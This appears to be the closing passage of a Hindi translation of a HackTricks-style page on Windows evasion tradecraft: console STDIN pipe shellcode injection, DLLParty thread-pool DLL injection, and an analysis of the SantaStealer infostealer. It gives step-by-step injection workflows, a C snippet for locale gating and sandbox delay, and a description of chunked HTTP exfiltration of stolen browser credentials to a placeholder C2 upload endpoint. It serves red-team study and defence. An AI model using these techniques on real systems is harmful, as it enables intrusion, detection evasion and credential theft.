## <span class="translation-source-anchor" id="console-stdin-pipe-injection"></span>कंसोल STDIN पाइप इंजेक्शन

इंटरैक्टिव कंसोल चाइल्ड को **पेलोड-ट्रांसफ़र प्रिमिटिव** के रूप में भी इस्तेमाल किया जा सकता है। इंजेक्टर चाइल्ड के स्टैंडर्ड इनपुट को पाइप पर रीडायरेक्ट करता है और एक मार्कर के बाद शेलकोड भेजता है। कंसोल प्रोग्राम द्वारा डेटा को अपनी निजी मेमोरी में पढ़ लेने के बाद, इंजेक्टर उस बफ़र को ढूँढ़ता है, उसे एक्ज़ीक्यूटेबल बनाता है और चाइल्ड थ्रेड को उस पर रीडायरेक्ट करता है। इससे `VirtualAllocEx` और `WriteProcessMemory` से बचा जाता है, लेकिन यह अब भी प्रोसेस इंजेक्शन है, कोई सामान्य EDR बाईपास नहीं।<sup>[[41]](#references)</sup>

"नेम्ड-पाइप" कहे जाने के बावजूद, संदर्भ कार्यान्वयन `CreatePipe` को कॉल करता है, जो एक **अनाम पाइप** बनाता है। Windows आंतरिक रूप से अनाम पाइपों को विशिष्ट नाम वाले पाइप ऑब्जेक्ट के ज़रिए लागू करता है, लेकिन PoC न तो कोई `\\.\pipe\<name>` पाथ चुनता है और न ही `CreateNamedPipe` को कॉल करता है। यह डिफ़ॉल्ट सुरक्षा डिस्क्रिप्टर के साथ इनहेरिट किए जा सकने वाले हैंडल बनाता है, रीड हैंडल को `STARTUPINFO.hStdInput` में रखता है, `STARTF_USESTDHANDLES` सेट करता है और हैंडल इनहेरिटेंस सक्षम करके नया चाइल्ड लॉन्च करता है। इसलिए, यह PoC दिए गए कंसोल एक्ज़ीक्यूटेबल को लॉन्च करता है; यह उसकी पाइप को किसी मौजूदा प्रोसेस से नहीं जोड़ता।<sup>[[41]](#references)[[42]](#references)[[43]](#references)</sup>

### <span class="translation-source-anchor" id="reference-workflow"></span>संदर्भ वर्कफ़्लो

इम्प्लीमेंटेशन में निम्नलिखित क्रम का उपयोग होता है:<sup>[[41]](#references)</sup>

1. चाइल्ड के `STDIN` और `STDOUT` के लिए अनाम पाइप-पेयर बनाएँ। पैरेंट-साइड के दोनों हैंडल से इनहेरिटेंस हटाएँ और प्रोसेस बनाने के बाद पैरेंट में चाइल्ड-साइड की डुप्लिकेट प्रतियाँ बंद कर दें।
2. `CREATE_NEW_CONSOLE` के साथ `netsh.exe` या `nslookup.exe` जैसे इंटरैक्टिव एक्ज़ीक्यूटेबल को लॉन्च करें। चाइल्ड रीडायरेक्ट किए गए मानक हैंडल इनहेरिट करता है।
3. पैरेंट-साइड `STDIN` हैंडल के ज़रिए `WriteFile` का उपयोग करके पूरा बाइनरी `rawData` ऐरे भेजें। कंसोल प्रोग्राम बाइट्स पढ़ता है और उनकी एक प्रति अपने निजी कमिट किए गए क्षेत्रों में से किसी एक में रखता है।
4. चाइल्ड का एड्रेस स्पेस `VirtualQueryEx` से देखें, संभावित `MEM_PRIVATE` क्षेत्रों को `ReadProcessMemory` से पढ़ें, और `rawData` की शुरुआत में मौजूद मार्कर खोजें।
5. पता लगाए गए बफ़र की सुरक्षा को `VirtualProtectEx` से `PAGE_EXECUTE_READWRITE` में बदलें।
6. मुख्य थ्रेड की पहचान करें, उसे सस्पेंड करें, `NtSetContextThread` से `found_address + 0x19` को `RIP` में सेट करें और उसे फिर से शुरू करें।

```powershell
InjectSetConsole.exe C:\Windows\System32\netsh.exe
```

दिया गया इम्प्लीमेंटेशन केवल x64 के लिए है: यह `CONTEXT.Rip` में बदलाव करता है और इसमें एम्बेड किया गया पेलोड x64 शेलकोड है। `rawData` की शुरुआत में 25-बाइट का मार्कर है, इसलिए एक्ज़ीक्यूटेबल बाइट्स हेक्साडेसिमल ऑफ़सेट `0x19` से शुरू होते हैं। पेलोड बदलते समय, इस लेआउट को बनाए रखें या मार्कर, सर्च वेक्टर, ऐरे का आकार और एक्ज़ीक्यूशन ऑफ़सेट—इन सभी को साथ-साथ अपडेट करें। सोर्स टिप्पणियों में `0x0A`, `0x0D` और `0x1A` को भी निषिद्ध वर्ण बताया गया है। यह वर्कफ़्लो चाइल्ड के टोकन या विशेषाधिकारों में बदलाव नहीं करता।<sup>[[41]](#references)</sup>

छोटे नेटिव हेल्पर और पेलोड कंपाइलेशन पैटर्न के लिए [Windows C Payloads](windows-local-privilege-escalation/windows-c-payloads.md) देखें।

## <span class="translation-source-anchor" id="thread-pool-callback-dll-injection-without-shellcode-dllparty"></span>शेलकोड के बिना थ्रेड-पूल कॉलबैक DLL इंजेक्शन (DLLParty)

DLLParty, PoolParty-शैली के थ्रेड-पूल इंजेक्शन को इस तरह अनुकूलित करता है कि मौजूदा टार्गेट वर्कर, इंजेक्ट किए गए कॉलबैक स्टब को चलाने के बजाय `LoadLibraryA` को कॉल करे। इसका डिस्पैच प्रिमिटिव, टार्गेट पूल के I/O कंप्लीशन पोर्ट पर क्यू किया गया `TP_DIRECT` कंप्लीशन है। यह प्रोसेस अनुमतियों को बायपास नहीं करता: PoC `OpenProcess(PROCESS_ALL_ACCESS)` को कॉल करता है और इसके लिए पढ़ने/लिखने योग्य टार्गेट मेमोरी तथा डुप्लिकेट किए जा सकने वाले वर्कर-फ़ैक्टरी और कंप्लीशन-पोर्ट हैंडल आवश्यक हैं।<sup>[[46]](#references)[[47]](#references)</sup>

Windows x64 पर, वर्कर अपने स्टैक-आधारित `TP_CALLBACK_INSTANCE` का पॉइंटर `RCX` में देता है, जो पहला कॉलबैक आर्ग्युमेंट है। `LoadLibraryA` उसी पॉइंटर को `LPCSTR` के रूप में समझता है। परीक्षित पथ में, `TppWorkerThread` पॉइंटर को `RSP+0x178` पर बनाता है, जबकि उस ऑब्जेक्ट में उसका पहला सामान्य लेखन `RSP+0x1d0` पर होता है। इसलिए, इस 0x58-बाइट उपसर्ग में समा सकने वाला नल-टर्मिनेटेड DLL पथ इंस्टेंस की शुरुआत में रखा जा सकता है और डिस्पैच से पहले उस पर ओवरराइट नहीं होगा। यह किसी विशिष्ट बिल्ड का अवलोकन है, Windows ABI की दस्तावेज़ित गारंटी नहीं।<sup>[[46]](#references)[[47]](#references)</sup>

संदर्भ वर्कफ़्लो यह है:<sup>[[46]](#references)[[47]](#references)</sup>

1. `NtQuerySystemInformation(SystemHandleInformation)` से टार्गेट के हैंडल सूचीबद्ध करें और ऑब्जेक्ट प्रकारों की क्वेरी करके `TpWorkerFactory` की पहचान करें। वर्कर-फ़ैक्टरी हैंडल डुप्लिकेट करें और `WorkerFactoryBasicInformation` की क्वेरी करें; `StartParameter` से रिमोट `TP_POOL` मिलता है। `TotalWorkerCount == 0` वाली फ़ैक्टरियों को छोड़ दें।
2. `TP_POOL.CompletionPort` पढ़ें और पूल की निजी वर्कर सूची में आगे बढ़ें। परीक्षित Windows 10 19045 x64 बिल्ड (`ntdll.dll 10.0.19041.4842`) में, इसका हेड `pool+0x60` पर है; हर लिंक `worker+0x10` पर है, इसलिए कॉलबैक-इंस्टेंस स्लॉट `worker+0x38` पर `link+0x28` के बराबर है। PoC पॉइंटर अलाइनमेंट, लिंक की पारस्परिकता, पूल का स्वामित्व, गैर-शून्य थ्रेड ID, दोहराए गए नोड और स्थिर सूची हेड की जाँच करता है।
3. DLL पथ को पुनर्प्राप्त किए गए **हर** वर्कर स्लॉट में लिखें, क्योंकि कतारबद्ध completion को कोई भी वर्कर संसाधित कर सकता है। लिखने योग्य लक्ष्य मेमोरी में `TP_DIRECT` रखें, जिसमें `Callback = LoadLibraryA` हो। PoC, `VirtualAllocEx` के बजाय वर्कर स्टैक पर `last_slot-0x500` का उपयोग करता है; यह ऑफ़सेट प्रयोगात्मक है और सक्रिय स्टैक डेटा से टकराना नहीं चाहिए।
4. लक्ष्य completion-port हैंडल की प्रतिलिपि बनाएँ और `ZwSetIoCompletion(port, remote_direct, 0, 0, 0)` कॉल करें। रिमोट `TP_DIRECT` पता completion key है। फिर कोई मौजूदा वर्कर अपने ओवरराइट किए गए callback-instance पॉइंटर के साथ `LoadLibraryA` चलाता है और लक्ष्य के लिए पहले से सुलभ DLL लोड करता है।

PoC लक्ष्य PID (`DLLParty.exe <target_pid>`) लेता है और `DLLParty.cpp` में हार्ड-कोड किया हुआ DLL पथ उपयोग करता है; x64 एक्ज़ीक्यूटेबल बनाने से पहले ऐसा पथ सेट करें जो लक्ष्य के लिए सुलभ हो। यह रिमोट कॉलबैक के रूप में अपनी प्रक्रिया के `LoadLibraryA` पते का भी उपयोग करता है, इसलिए यह मानता है कि वह पता लक्ष्य में मान्य है। कोड पथ की लंबाई को 0x58-बाइट प्रीफ़िक्स से तुलना करके नहीं जाँचता, न ही यह सुनिश्चित करता है कि अंतिम एलिमेंट को इंडेक्स करने से पहले वर्कर ट्रैवर्सल को कोई स्लॉट मिला था। लक्ष्य बिल्ड के लिए निजी ऑफ़सेट, स्टैक लेआउट और लिखने योग्य स्थान को दोबारा सत्यापित करें। `CreateRemoteThreadEx`, शेलकोड और `VirtualAllocEx` को छोड़ देने से प्रक्रियाओं के बीच मेमोरी लिखना या DLL लोड होने की टेलीमेट्री समाप्त नहीं होती।<sup>[[46]](#references)[[47]](#references)</sup>

## <span class="translation-source-anchor" id="santastealer-tradecraft-for-fileless-evasion-and-credential-theft"></span>फ़ाइलरहित बचाव और क्रेडेंशियल चोरी के लिए SantaStealer की कार्य-पद्धति

SantaStealer (जिसे BluelineStealer के नाम से भी जाना जाता है) दिखाता है कि आधुनिक इन्फ़ो-स्टीलर AV बायपास, विश्लेषण-विरोधी उपाय और क्रेडेंशियल तक पहुँच को एक ही कार्यप्रवाह में कैसे मिलाते हैं।<sup>[[24]](#references)</sup>

### <span class="translation-source-anchor" id="keyboard-layout-gating--sandbox-delay"></span>कीबोर्ड लेआउट गेटिंग और सैंडबॉक्स विलंब

- एक कॉन्फ़िगरेशन फ़्लैग (`anti_cis`), `GetKeyboardLayoutList` के ज़रिए इंस्टॉल किए गए कीबोर्ड लेआउट की सूची बनाता है। यदि कोई सिरिलिक लेआउट मिलता है, तो सैंपल एक खाली `CIS` मार्कर बनाकर स्टीलर चलाने से पहले समाप्त हो जाता है। इससे यह सुनिश्चित होता है कि वह बाहर रखे गए लोकेल में कभी सक्रिय न हो, जबकि जाँच के लिए एक आर्टिफ़ैक्ट छोड़ जाता है।

```c
HKL layouts[64];
int count = GetKeyboardLayoutList(64, layouts);
for (int i = 0; i < count; i++) {
    LANGID lang = PRIMARYLANGID(HIWORD((ULONG_PTR)layouts[i]));
    if (lang == LANG_RUSSIAN) {
        CreateFileA("CIS", GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, 0, NULL);
        ExitProcess(0);
    }
}
Sleep(exec_delay_seconds * 1000); // config-controlled delay to outlive sandboxes
```

### <span class="translation-source-anchor" id="layered-check_antivm-logic"></span>स्तरित `check_antivm` लॉजिक

- वैरिएंट A प्रक्रिया सूची में आगे बढ़ता है, कस्टम रोलिंग चेकसम से हर नाम का हैश बनाता है और उसे डीबगर/सैंडबॉक्स की एम्बेडेड ब्लॉकलिस्ट से मिलाता है; यह कंप्यूटर नाम पर भी चेकसम दोहराता है और `C:\analysis` जैसी कार्यशील डायरेक्टरी जाँचता है।
- वैरिएंट B सिस्टम गुणों (प्रक्रियाओं की न्यूनतम संख्या, हाल का अपटाइम) का निरीक्षण करता है, VirtualBox ऐडिशन का पता लगाने के लिए `OpenServiceA("VBoxGuest")` कॉल करता है और सिंगल-स्टेपिंग का पता लगाने हेतु स्लीप के आसपास समय-जाँच करता है। कोई भी संकेत मिलने पर मॉड्यूल लॉन्च होने से पहले प्रक्रिया रोक दी जाती है।

### <span class="translation-source-anchor" id="fileless-helper--double-chacha20-reflective-loading"></span>फ़ाइलरहित हेल्पर और डबल ChaCha20 रिफ़्लेक्टिव लोडिंग

- मुख्य DLL/EXE में Chromium क्रेडेंशियल हेल्पर एम्बेड होता है, जिसे या तो डिस्क पर लिखा जाता है या मेमोरी में मैन्युअल रूप से मैप किया जाता है; फ़ाइलरहित मोड में यह हेल्पर बिना कोई आर्टिफ़ैक्ट लिखे इम्पोर्ट/रिलोकेशन स्वयं हल करता है।
- यह हेल्पर दूसरे चरण की DLL को ChaCha20 से दो बार एन्क्रिप्ट करके संग्रहीत करता है (दो 32-बाइट कुंजियाँ और 12-बाइट नॉनस)। दोनों चरणों के बाद, यह ब्लॉब को रिफ़्लेक्टिव तरीके से लोड करता है (`LoadLibrary` के बिना) और [ChromElevator](https://github.com/xaitax/Chrome-App-Bound-Encryption-Decryption) से निकाले गए `ChromeElevator_Initialize/ProcessAllBrowsers/Cleanup` एक्सपोर्ट कॉल करता है।<sup>[[25]](#references)</sup>
- ChromElevator रूटीन, लाइव Chromium ब्राउज़र में इंजेक्ट करने, AppBound Encryption कुंजियाँ विरासत में लेने और ABE हार्डनिंग के बावजूद SQLite डेटाबेस से सीधे पासवर्ड/कुकीज़/क्रेडिट कार्ड डिक्रिप्ट करने के लिए डायरेक्ट-सिसकॉल रिफ़्लेक्टिव प्रोसेस होलोइंग का उपयोग करते हैं।


### <span class="translation-source-anchor" id="modular-in-memory-collection--chunked-http-exfil"></span>मॉड्यूलर इन-मेमोरी संग्रह और खंडों में HTTP डेटा-निकासी

- `create_memory_based_log` वैश्विक `memory_generators` फ़ंक्शन-पॉइंटर तालिका पर पुनरावृत्ति करता है और प्रत्येक सक्षम मॉड्यूल (Telegram, Discord, Steam, स्क्रीनशॉट, दस्तावेज़, ब्राउज़र एक्सटेंशन आदि) के लिए एक थ्रेड शुरू करता है। प्रत्येक थ्रेड साझा बफ़र में परिणाम लिखता है और लगभग 45 सेकंड की जॉइन अवधि के बाद अपनी फ़ाइलों की संख्या बताता है।
- काम पूरा होने पर, सब कुछ स्थिर रूप से लिंक की गई `miniz` लाइब्रेरी से `%TEMP%\\Log.zip` के रूप में ज़िप किया जाता है। इसके बाद `ThreadPayload1` 15 सेकंड रुकता है और HTTP POST के ज़रिए संग्रह को 10 MB के खंडों में `http://<C2>:6767/upload` पर भेजता है, ब्राउज़र के `multipart/form-data` बाउंड्री (`----WebKitFormBoundary***`) की नकल करते हुए। हर खंड में `User-Agent: upload`, `auth: <build_id>`, वैकल्पिक `w: <campaign_tag>` जोड़ा जाता है, और अंतिम खंड में `complete: true` जोड़ा जाता है, ताकि C2 को पता चल सके कि पुनः संयोजन पूरा हो गया है।

## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [उन्नत बचाव-युक्तियाँ: सटीक मॉड्यूल स्टॉम्पिंग](https://medium.com/@toneillcodes/advanced-evasion-tradecraft-precision-module-stomping-b51feb0978fe)
- [2] [toneillcodes/windows-process-injection](https://github.com/toneillcodes/windows-process-injection)
- [3] [क्रिस्टल किट – ब्लॉग](https://rastamouse.me/crystal-kit/)
- [4] [रास्ता-माउस/क्रिस्टल-किट](https://github.com/rasta-mouse/Crystal-Kit)
- [5] [Elastic – कॉल स्टैक: मैलवेयर को अब मुफ़्त में कोई छूट नहीं](https://www.elastic.co/security-labs/call-stacks-no-more-free-passes-for-malware)
- [6] [क्रिस्टल पैलेस – दस्तावेज़](https://tradecraftgarden.org/docs.html)
- [7] [simplehook – नमूना](https://tradecraftgarden.org/simplehook.html)
- [8] [stackcutting – नमूना](https://tradecraftgarden.org/stackcutting.html)
- [9] [Draugr – कॉल-स्टैक स्पूफ़िंग PIC](https://github.com/NtDallas/Draugr)
- [10] [Unit42 – DarkCloud Stealer के लिए नई संक्रमण शृंखला और ConfuserEx-आधारित अस्पष्टीकरण](https://unit42.paloaltonetworks.com/new-darkcloud-stealer-infection-chain/)
- [11] [Synacktiv – क्या आपको अपने ज़ीरो ट्रस्ट पर भरोसा करना चाहिए? Zscaler के पोश्चर चेक को बायपास करना](https://www.synacktiv.com/en/publications/should-you-trust-your-zero-trust-bypassing-zscaler-posture-checks.html)
- [12] [Check Point Research – ToolShell से पहले: Storm-2603 के पिछले रैंसमवेयर अभियानों की पड़ताल](https://research.checkpoint.com/2025/before-toolshell-exploring-storm-2603s-previous-ransomware-operations/)
- [13] [Hexacorn – DLL ForwardSideLoading: फ़ॉरवर्ड किए गए एक्सपोर्ट का दुरुपयोग](https://www.hexacorn.com/blog/2025/08/19/dll-forwardsideloading/)
- [14] [Windows 11 फ़ॉरवर्ड किए गए एक्सपोर्ट की सूची (apis_fwd.txt)](https://hexacorn.com/d/apis_fwd.txt)
- [15] [Microsoft Learn – डायनेमिक-लिंक लाइब्रेरी खोज क्रम](https://learn.microsoft.com/en-us/windows/win32/dlls/dynamic-link-library-search-order)
- [16] [Microsoft Learn – प्रोसेस सुरक्षा और एक्सेस अधिकार](https://learn.microsoft.com/en-us/windows/win32/procthread/process-security-and-access-rights)
- [17] [Microsoft – EKU संदर्भ (MS-PPSEC)](https://learn.microsoft.com/openspecs/windows_protocols/ms-ppsec/651a90f3-e1f5-4087-8503-40d804429a88)
- [18] [सिसइंटरनल्स – प्रोसेस मॉनिटर](https://learn.microsoft.com/sysinternals/downloads/procmon)
- [19] [CreateProcessAsPPL लॉन्चर](https://github.com/2x7EQ13/CreateProcessAsPPL)
- [20] [Zero Salarium – संरक्षित प्रोसेस लाइट (PPL) के समर्थन से EDR का मुकाबला](https://www.zerosalarium.com/2025/08/countering-edrs-with-backing-of-ppl-protection.html)
- [21] [Zero Salarium – फ़ोल्डर रीडायरेक्ट तकनीक से Windows Defender के सुरक्षा कवच को तोड़ना](https://www.zerosalarium.com/2025/09/Break-Protective-Shell-Windows-Defender-Folder-Redirect-Technique-Symlink.html)
- [22] [Microsoft – mklink कमांड संदर्भ](https://learn.microsoft.com/windows-server/administration/windows-commands/mklink)
- [23] [Check Point Research – शुद्ध पर्दे के पीछे: RAT से बिल्डर और फिर कोडर तक](https://research.checkpoint.com/2025/under-the-pure-curtain-from-rat-to-builder-to-coder/)
- [24] [Rapid7 – SantaStealer शहर में आ रहा है: एक नया, महत्वाकांक्षी जानकारी चुराने वाला मैलवेयर](https://www.rapid7.com/blog/post/tr-santastealer-is-coming-to-town-a-new-ambitious-infostealer-advertised-on-underground-forums)
- [25] [ChromElevator – Chrome App Bound एन्क्रिप्शन डिक्रिप्शन](https://github.com/xaitax/Chrome-App-Bound-Encryption-Decryption)
- [26] [Check Point Research – GachiLoader: API ट्रेसिंग से Node.js मैलवेयर को निष्प्रभावी करना](https://research.checkpoint.com/2025/gachiloader-node-js-malware-with-api-tracing/)
- [27] [स्लीपिंग ब्यूटी: Crystal Palace के साथ Adaptix को सुलाना](https://maorsabag.github.io/posts/adaptix-stealthpalace/sleeping-beauty/)
- [28] [SensePost – प्रोसेस पैरामीटर पॉइज़निंग](https://sensepost.com/blog/2026/process-parameter-poisoning/)
- [29] [ऑरेंज साइबरडिफेंस – p3-loader](https://github.com/Orange-Cyberdefense/p3-loader)
- [30] [स्लीपिंग ब्यूटी II: CFG, CET और स्टैक स्पूफिंग](https://maorsabag.github.io/posts/adaptix-stealthpalace/sleeping-beauty-ii)
- [31] [Ekko स्लीप ऑब्फ़स्केशन](https://github.com/Cracked5pider/Ekko)
- [32] [SysWhispers4 – GitHub](https://github.com/JoasASantos/SysWhispers4)
- [33] [blog.xpnsec.com - अपना Dotnet Etw छिपाना](https://blog.xpnsec.com/hiding-your-dotnet-etw)
- [34] [repnz/etw-providers-docs](https://github.com/repnz/etw-providers-docs)
- [35] [trustedsec.com - रेड टीम अभियानों में Chrome Remote Desktop का दुरुपयोग: एक व्यावहारिक मार्गदर्शिका](https://trustedsec.com/blog/abusing-chrome-remote-desktop-on-red-team-operations-a-practical-guide)
- [36] [Check Point Research - BTR Reforged: Defender के Remediation Driver को कर्नेल ऑपरेशन प्रिमिटिव के रूप में हथियार बनाना](https://research.checkpoint.com/2026/btr-reforged-weaponizing-defenders-remediation-driver-as-a-kernel-operation-primitive/)
- [37] [Dump-GUY - BTR_CLI](https://github.com/Dump-GUY/BTR_CLI)
- [38] [MDSec Function Peekaboo का सहयोगी कोड](https://github.com/mdsecactivebreach/functionpeekaboo)
- [39] [MDSec - Function Peekaboo: LLVM का उपयोग करके स्वयं को छिपाने वाले फ़ंक्शन बनाना](https://mdsec.co.uk/2025/10/function-peekaboo-crafting-self-masking-functions-using-llvm/)
- [40] [Microsoft Learn - VirtualProtect](https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-virtualprotect)
- [41] [TwoSevenOneT - InjectSetConsole स्रोत](https://github.com/TwoSevenOneT/InjectSetConsole)
- [42] [Microsoft Learn - CreatePipe फ़ंक्शन](https://learn.microsoft.com/en-us/windows/win32/api/namedpipeapi/nf-namedpipeapi-createpipe)
- [43] [Microsoft Learn - रीडायरेक्ट किए गए इनपुट और आउटपुट के साथ चाइल्ड प्रोसेस बनाना](https://learn.microsoft.com/en-us/windows/win32/procthread/creating-a-child-process-with-redirected-input-and-output)
- [44] [Praetorian - GhostPack Necromancy: WasmForge के साथ C# टूल्स को फिर से गढ़ना](https://praetorian.com/blog/wasmforge-csharp-ghostpack-edr-evasion)
- [45] [WasmForge - C# / .NET प्रोजेक्ट्स को कंपाइल करना](https://github.com/praetorian-inc/wasmforge/blob/main/docs/CSHARP.md)
- [46] [DLLParty का प्रूफ़-ऑफ़-कॉन्सेप्ट और स्रोत](https://github.com/epersic/DLLParty)
- [47] [DLLParty — शेलकोड-रहित DLL इंजेक्शन के लिए थ्रेड पूल के आंतरिक कामकाज का दुरुपयोग](https://medium.com/@persic.eno/dllparty-abusing-thread-pool-internals-for-shellcodeless-dll-injection-7c84106f7745)
- [48] [EMBER2024 बेंचमार्क डेटासेट और thrember टूलिंग](https://github.com/FutureComputing4AI/EMBER2024)
- [49] [रेड टीम इम्प्लांट का मूल्यांकन करने के लिए EMBER2024 का उपयोग](https://mez0.cc/posts/evaluating-implants-with-ember/)
- [50] [MSec Operations – मशीन लर्निंग-आधारित पहचान से बचना](https://msecops.de/blog/posts/ml-evasion/)
- [51] [Kaspersky Securelist – NetamLoader XAML-आधारित .NET लोडिंग फ़्रेमवर्क](https://securelist.com/netamloader/121676)
- [52] [Microsoft Learn – AMSI_RESULT एन्यूमरेशन](https://learn.microsoft.com/en-us/windows/win32/api/amsi/ne-amsi-amsi_result)
- [53] [Microsoft Learn – IAntimalware::Scan मेथड](https://learn.microsoft.com/en-us/windows/win32/api/amsi/nf-amsi-iantimalware-scan)
- [54] [Zscaler ThreatLabz - 2CLoader का तकनीकी विश्लेषण](https://zscaler.com/blogs/security-research/2cloader-new-malware-loader-delivering-vidar-and-remus)
- [55] [tprtdll-Injection का अवलोकन और एक्सपोर्ट इन्वेंटरी](https://github.com/ivancabrera02/tprtdll-Injection/blob/main/README.md)
- [56] [Trusted-twin सेल्फ-इंजेक्शन PoC](https://github.com/ivancabrera02/tprtdll-Injection/blob/main/trustedtwin_self.cpp)
- [57] [Trusted-twin क्रॉस-प्रोसेस इंजेक्शन PoC](https://github.com/ivancabrera02/tprtdll-Injection/blob/main/trustedtwin_cross.cpp)
- [58] [स्क्रिप्टब्लॉक स्मगलिंग शोधपत्र](https://www.mdpi.com/2624-800X/4/2/8)
- [59] [BC-SECURITY PowerShell ScriptBlock स्मगलिंग PoC](https://github.com/BC-SECURITY/ScriptBlock-Smuggling/blob/main/ScriptBlockSmuggling.ps1)
- [60] [iPurple ScriptBlock Smuggling का विवरण](https://ipurple.team/2026/11/11/scriptblock-smuggling/)

{{#include ../banners/hacktricks-training.md}}
